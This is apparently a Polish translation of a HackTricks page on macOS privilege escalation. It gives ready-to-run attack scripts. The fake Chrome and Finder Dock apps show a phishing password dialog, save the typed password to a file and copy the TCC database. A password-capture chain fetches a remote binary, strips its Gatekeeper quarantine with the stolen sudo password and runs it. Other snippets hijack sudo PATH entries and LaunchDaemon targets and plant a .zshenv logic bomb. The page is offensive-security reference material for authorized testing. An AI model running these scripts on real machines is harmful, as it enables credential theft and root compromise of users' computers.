# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Eskalacja uprawnień w macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Eskalacja uprawnień TCC

Jeśli szukasz informacji o eskalacji uprawnień TCC, przejdź do:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Eskalacja uprawnień w Linuksie

Wiele technik eskalacji uprawnień dotyczących Linuksa i innych systemów uniksopodobnych ma zastosowanie również w macOS. Zobacz:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interakcja z użytkownikiem

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Przejęcie sudo

Oryginalną [technikę przejęcia sudo znajdziesz we wpisie o eskalacji uprawnień w Linuksie](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

macOS **zachowuje** **`PATH`** użytkownika, gdy ten uruchamia **`sudo`**. Oznacza to, że innym sposobem przeprowadzenia tego ataku byłoby **przejęcie innych plików binarnych** , które ofiara nadal uruchomi podczas **korzystania z sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Zwróć uwagę, że użytkownik korzystający z terminala prawdopodobnie ma zainstalowany **Homebrew**. Można więc przejąć pliki binarne w **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Podszywanie się pod Dock

Stosując **inżynierię społeczną** , można **podszyć się na przykład pod Google Chrome** w Docku i faktycznie uruchomić własny skrypt:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Kilka sugestii:

- Sprawdź, czy w Docku jest Chrome, a jeśli tak, **usuń** ten wpis i **dodaj** **fałszywy** **wpis Chrome w tym samym miejscu** w tablicy Docka.

<details>
<summary>Skrypt do podszywania się pod Chrome w Docku</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Kilka sugestii:

- Nie można **usunąć Findera z Docka**, więc jeśli chcesz dodać go do Docka, możesz umieścić fałszywego Findera tuż obok prawdziwego. W tym celu należy **dodać wpis fałszywego Findera na początku tablicy Docka**.
- Inną opcją jest nieumieszczanie go w Docku i po prostu jego otwarcie — komunikat „Finder chce sterować Finderem” nie jest aż tak dziwny.
- Innym sposobem na **eskalację uprawnień do roota bez pytania** o hasło za pomocą okropnego okna dialogowego jest sprawienie, by Finder rzeczywiście poprosił o hasło w celu wykonania uprzywilejowanej czynności:
  - Poproś Findera o skopiowanie nowego pliku **`/etc/pam.d`** **`sudo`** (monit o hasło będzie informował: „Finder chce skopiować sudo”)
  - Poproś Findera o skopiowanie nowego **wtyczki autoryzacyjnej** (możesz ustawić nazwę pliku tak, aby monit o hasło informował: „Finder chce skopiować Finder.bundle”)

<details>
<summary>Skrypt do podszywania się pod Findera w Docku</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Wyłudzanie hasła w monicie + ponowne użycie sudo

Złośliwe oprogramowanie często nadużywa interakcji z użytkownikiem, aby **przechwycić hasło umożliwiające użycie sudo** i programowo je ponownie wykorzystać. Typowy przebieg:

1. Ustal zalogowanego użytkownika za pomocą `whoami`.
2. **Powtarzaj monity o hasło** , aż `dscl . -authonly "$user" "$pw"` zwróci powodzenie.
3. Zapisz dane uwierzytelniające w pamięci podręcznej (np. `/tmp/.pass`) i wykonuj działania wymagające uprawnień za pomocą `sudo -S` (hasło przekazywane przez stdin).

Przykładowy minimalny łańcuch:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Skradzione hasło można następnie ponownie wykorzystać, aby **usunąć kwarantannę Gatekeepera poleceniem `xattr -c`**, skopiować LaunchDaemons lub inne pliki wymagające uprawnień oraz uruchamiać kolejne etapy bez interakcji użytkownika.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Weryfikowanie przechwyconych haseł za pomocą PAM

Monit o bezpieczne hasło, wyglądający jak natywny, może zebrać hasło do konta i zweryfikować je w procesie za pośrednictwem PAM, zamiast uruchamiać `dscl`, `security` lub `osascript`. Wywołujący rozpoczyna transakcję PAM za pomocą `pam_start`, przekazuje podane hasło za pośrednictwem funkcji zwrotnej obsługującej konwersację, wywołuje `pam_authenticate` i zamyka transakcję za pomocą `pam_end`. Nieudana weryfikacja może spowodować powrót do pola hasła; udana potwierdza hasło bez uruchamiania osobnego procesu weryfikacji. Samo uwierzytelnianie PAM **nie** podnosi uprawnień wywołującego ani nie upoważnia go do wykonywania operacji wymagających uprawnień.<sup>[[9]](#references)[[10]](#references)</sup>

Jeśli hasła logowania i pęku kluczy są takie same, przechwycone hasło może również posłużyć do operacji wymagających bieżącego hasła pęku kluczy; zobacz [ograniczenia list ACL i list partycji pęku kluczy](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Nowsze wektory specyficzne dla macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Przestarzały mechanizm `AuthorizationExecuteWithPrivileges` nadal działa

`AuthorizationExecuteWithPrivileges` uznano za przestarzały w wersji 10.7, ale **nadal działa w Sonoma/Sequoia**. Wiele komercyjnych programów aktualizujących wywołuje `/usr/libexec/security_authtrampoline`, przekazując niezaufaną ścieżkę. Jeśli docelowy plik binarny jest zapisywalny przez użytkownika, możesz podstawić trojana i wykorzystać wiarygodny monit:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Połącz to z **opisanymi wyżej sztuczkami maskującymi** , aby wyświetlić wiarygodnie wyglądające okno dialogowe z prośbą o hasło.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Analiza uprzywilejowanych pomocników / XPC

Wiele współczesnych luk umożliwiających eskalację uprawnień w aplikacjach innych firm na macOS ma ten sam schemat: **LaunchDaemon działający jako root** udostępnia **usługę Mach/XPC** z **`/Library/PrivilegedHelperTools`**, a następnie pomocnik albo **nie weryfikuje klienta**, weryfikuje go **zbyt późno** (wyścig związany z PID) albo udostępnia **metodę działającą jako root** , która korzysta ze **ścieżki/skryptu kontrolowanego przez użytkownika**. To właśnie ta klasa błędów leży u podstaw wielu niedawnych problemów z pomocnikami w klientach VPN, programach uruchamiających gry i programach aktualizujących.<sup>[[2]](#references)</sup>

Krótka lista kontrolna wstępnej analizy:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Zwróć szczególną uwagę na pomocniki, które:

- nadal przyjmują żądania **po odinstalowaniu** , ponieważ zadanie pozostało załadowane w `launchd`
- uruchamiają skrypty lub odczytują konfigurację ze ścieżek **`/Applications/...`** albo innych lokalizacji zapisywalnych przez użytkowników niebędących rootem
- polegają na **weryfikacji PID** lub **weryfikacji wyłącznie identyfikatora pakietu** , które mogą być podatne na wyścig

Więcej informacji o błędach autoryzacji pomocników znajdziesz na [tej stronie](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Ścieżki systemu plików przekazywane do powłoki z uprawnieniami roota

Agent monitorujący pliki z uprawnieniami roota może zmienić zwykłe utworzenie pliku w wykonanie kodu, jeśli formatuje ścieżkę `srcFile` lub `trgfile` ze zdarzenia jako polecenie i uruchamia je za pomocą `NSTask` jako `/bin/bash -c`. W zgłoszonych wersjach agenta Proofpoint ITM dla macOS 4.4.3.148–5.0.1 usługa FAM działająca jako root robiła to, gdy funkcja OneDrive Known Folder Move (KFM) zgłaszała zmiany w zarządzanym katalogu `~/Documents` lub `~/Desktop`. Cudzysłowy wokół ścieżki **nie** chroniły jej: Bash nadal interpretuje `$(...)` i odwrotne apostrofy wewnątrz cudzysłowów.<sup>[[11]](#references)</sup>

W ramach autoryzowanego testu potwierdź, że FAM działa jako root i otrzymuje zdarzenia z katalogu zarządzanego przez OneDrive KFM. Kontrolowana nazwa pliku musi dosłownie zawierać składnię powłoki, bez jej wykonywania w powłoce tworzącej plik. Nazwa pliku nie może zawierać `/`, dlatego nie można użyć jako pojedynczej nazwy pliku podstawienia, które zawiera ścieżkę. Sprawdź efektywną tożsamość usługi, zamiast wnioskować o niej na podstawie właściciela pliku znacznika.<sup>[[11]](#references)</sup>

**Nieskuteczna próba z nazwą pliku:** Poniższy przykład nie tworzy zamierzonego pliku. Znak `/` w dosłownym podstawieniu jest traktowany jako separator ścieżki, a nie część nazwy pliku, więc końcowy odczyt nie może potwierdzić wykonania jako root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Ten sam błąd polegający na przekazaniu ścieżki do powłoki występował również podczas sprawdzania etykiet Microsoft Information Protection (MIP) w plikach `.docx`, `.xlsx` i `.pptx`: `OITMIPLabels.initWithFile:` budowała polecenie powłoki dla `/usr/bin/file`, a `getXMLFromDoc:` budowała je dla `unzip -p` i `docProps/custom.xml`. To **alternatywny sposób wywołania tego samego wstrzyknięcia**, a nie odrębny mechanizm wykorzystania podatności; przed testem potwierdź, że funkcja przetwarzania etykiet rzeczywiście obsługuje kontrolowany plik.<sup>[[11]](#references)</sup>

Podczas analizy binarnej sprawdź miejsca wywołań `NSTask setLaunchPath:` w agencie ARM64 Mach-O, prześledź użycie ciągu `/bin/bash` i sprawdź, czy argumenty `NSString stringWithFormat:` pochodzą ze ścieżek zdarzeń systemu plików lub dokumentów. Użyj `fs_usage`, aby skorelować tworzenie plików, dostarczanie ich przez FileProvider i przetwarzanie przez usługę. Zgłoszone metody korzystały z tego samego wzorca uruchamiania powłoki; podstawy śledzenia opisano w artykule [inspekcja aplikacji macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Dziedziczenie środowiska skryptów PackageKit (CVE-2024-27822)

Dopóki Apple nie naprawiło tego w wersjach **Sonoma 14.5**, **Ventura 13.6.7** i **Monterey 12.7.5**, instalacje inicjowane przez użytkownika za pomocą **`Installer.app`** / **`PackageKit.framework`** mogły uruchamiać **skrypty PKG jako root w środowisku bieżącego użytkownika**. Oznacza to, że pakiet używający **`#!/bin/zsh`** wczytywałby plik **`~/.zshenv`** atakującego i uruchamiał go jako **root** , gdy ofiara instalowała pakiet.<sup>[[3]](#references)</sup>

Jest to szczególnie interesujące jako **logiczna bomba**: wystarczy uzyskać przyczółek na koncie użytkownika i możliwość zapisu do pliku startowego powłoki, a następnie czekać, aż użytkownik uruchomi dowolny podatny instalator oparty na **zsh** . Zasadniczo **nie** dotyczy to wdrożeń **MDM/Munki** , ponieważ są one uruchamiane w środowisku użytkownika root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Jeśli chcesz dokładniej poznać nadużycia związane z instalatorami, zajrzyj również na [tę stronę](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Kolizja miejsca docelowego instalacji za pośrednictwem `.localized`

Niektóre instalatory innych firm rejestrują demona LaunchDaemon działającego jako root, którego plik wykonywalny wskazano stałą ścieżką wewnątrz `/Applications/Target.app`. Jeśli atakujący może wcześniej utworzyć ten pakiet aplikacji z **innym identyfikatorem pakietu**, Installer może zachować atrapę i umieścić właściwą aplikację w `/Applications/Target.localized/Target.app`. Demon nadal wskazuje pierwotną ścieżkę. W rezultacie plik wykonywalny kontrolowany przez atakującego, znajdujący się w atrapie pakietu, może później zostać uruchomiony jako root.<sup>[[8]](#references)</sup>

Najważniejsze warunki wstępne:<sup>[[8]](#references)</sup>

1. Atakujący może utworzyć oczekiwaną ścieżkę aplikacji lub sprawować nad nią kontrolę.
2. Pakiet nie usuwa kolidującego pakietu aplikacji.
3. Uprzywilejowane zadanie używa zakodowanej na stałe ścieżki wewnątrz tego pakietu.
4. Użytkownik lub proces MDM instaluje pakiet i rejestruje zadanie.

Wyszukaj przeniesione pakiety aplikacji, a następnie sprawdź cele LaunchDaemonów za pomocą pętli enumerującej z następnej sekcji:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Bezpieczniejszy instalator ustala końcową lokalizację pakietu aplikacji i umieszcza uprzywilejowane pliki wykonywalne w lokalizacji należącej do roota, takiej jak `/Library/PrivilegedHelperTools`. Przed zarejestrowaniem lub uruchomieniem zadania powinien również zweryfikować właściciela i podpis kodu.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Przejęcie zapisywalnego celu LaunchDaemon

Plik plist LaunchDaemon może należeć do roota, podczas gdy jego wpis `Program` lub pierwszy wpis `ProgramArguments` wskazuje katalog, w którym użytkownik ma uprawnienia do zapisu. Sprawdź **całą ścieżkę**, a nie tylko uprawnienia pliku wykonywalnego. Jeśli katalog nadrzędny jest zapisywalny, atakujący może zmienić nazwę pliku wykonywalnego należącego do roota i utworzyć w jego miejscu zamiennik. Zamiennik zostanie uruchomiony jako root przy następnym starcie zadania. Wystarczy ponowne uruchomienie komputera lub zwykłe ponowne uruchomienie usługi. Atakujący nie potrzebuje uprawnień, aby uruchomić `launchctl bootstrap` w domenie systemowej.<sup>[[7]](#references)</sup>

Najpierw wylicz każdy cel i jego bezpośredni katalog nadrzędny:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Jeśli plik lub jego katalog nadrzędny jest zapisywalny, zachowaj oryginalny plik binarny i zastąp ścieżkę wykonywalnym ładunkiem. Następnie poczekaj, aż już załadowany demon uruchomi się ponownie.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Wyścig wskaźnika poświadczeń SMR w XNU (CVE-2025-24118)

Podatna ścieżka `kauth_cred_proc_update` aktualizowała `proc_ro.p_ucred` za pomocą nieatomowego API `zalloc_ro_mut`, podczas gdy czytelnicy SMR odczytywali wskaźnik bez blokady. Publiczny wyzwalacz wykorzystuje specjalnie przygotowany plik binarny z ustawionym bitem setgid. Jeden wątek przełącza się między rzeczywistym i efektywnym identyfikatorem grupy, podczas gdy inny wątek wielokrotnie wywołuje wywołanie systemowe, takie jak `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Traktuj to jako **prymityw wyścigu**, a nie gotowy exploit uzyskujący uprawnienia roota. Opublikowany PoC demonstruje rozerwany wskaźnik poświadczeń. Zazwyczaj kończy się to paniką jądra. Badacz odtworzył uszkodzenie wyłącznie na procesorach Intel i nie zapewnił deterministycznej kontroli nad wynikowym obiektem poświadczeń. Apple zmieniło aktualizację na atomową zamianę wskaźnika w macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Obejście SIP przez Asystenta migracji („Migraine”, CVE-2023-32369)

Nawet jeśli masz już uprawnienia roota, SIP nadal blokuje zapisy w lokalizacjach systemowych. Błąd **Migraine** wykorzystuje uprawnienie Asystenta migracji `com.apple.rootless.install.heritable`, aby uruchomić proces potomny dziedziczący możliwość obejścia SIP i nadpisujący chronione ścieżki (np. `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Łańcuch ataku:

1. Uzyskaj uprawnienia roota w działającym systemie.
2. Uruchom `systemmigrationd` za pomocą spreparowanego stanu, aby wykonał plik binarny kontrolowany przez atakującego.
3. Użyj odziedziczonego uprawnienia, aby zmodyfikować pliki chronione przez SIP i zachować zmiany nawet po ponownym uruchomieniu.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Przemycanie wyrażeń NSPredicate/XPC (klasa błędów CVE-2023-23530/23531)

Wiele demonów Apple akceptuje obiekty **NSPredicate** przez XPC i sprawdza wyłącznie pole `expressionType`, które jest kontrolowane przez atakującego. Tworząc predykat, który wywołuje dowolne selektory, można uzyskać **wykonanie kodu w usługach XPC działających z uprawnieniami roota/systemowymi** (np. `coreduetd`, `contextstored`). W połączeniu z początkowym wyjściem z piaskownicy aplikacji daje to **eskalację uprawnień bez monitów użytkownika**. Szukaj punktów końcowych XPC, które deserializują predykaty i nie mają solidnego mechanizmu weryfikacji.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC — eskalacja uprawnień roota

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 — obejście TCC i eskalacja uprawnień za pomocą mount_apfs

**Każdy użytkownik** (nawet nieuprzywilejowany) może utworzyć i zamontować migawkę Time Machine za pomocą `-o noowners` i **uzyskać dostęp do WSZYSTKICH plików** tej migawki, omijając kontrole własności na aktywnym woluminie. Jedyne wymagane uprawnienie to przyznanie używanej aplikacji (takiej jak `Terminal`) **pełnego dostępu do dysku** (`kTCCServiceSystemPolicyAllfiles`).

Polecenia i pełne wyjaśnienie znajdują się na stronie poświęconej obejściom TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Informacje poufne

Może to być przydatne do eskalacji uprawnień:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Pentest Partners — rok 2025, rok infostealera](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: lokalna eskalacja uprawnień w AWS Client VPN dla macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: eskalacja uprawnień w macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Obejście SIP „Migraine” firmy Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center — nowa klasa błędów umożliwiających eskalację uprawnień w macOS i iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Przejęcie LaunchDaemon: eskalacja uprawnień i utrzymywanie dostępu przez niebezpieczne uprawnienia folderów](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [Lokalna eskalacja uprawnień w macOS przez katalog .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs — PamStealer: złośliwe oprogramowanie dla macOS podszywające się pod aplikację do zarządzania schowkiem](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist — MacSync pod lupą](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox — wstrzyknięcie polecenia z uprawnieniami roota w Proofpoint ITM na macOS za pośrednictwem FAM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
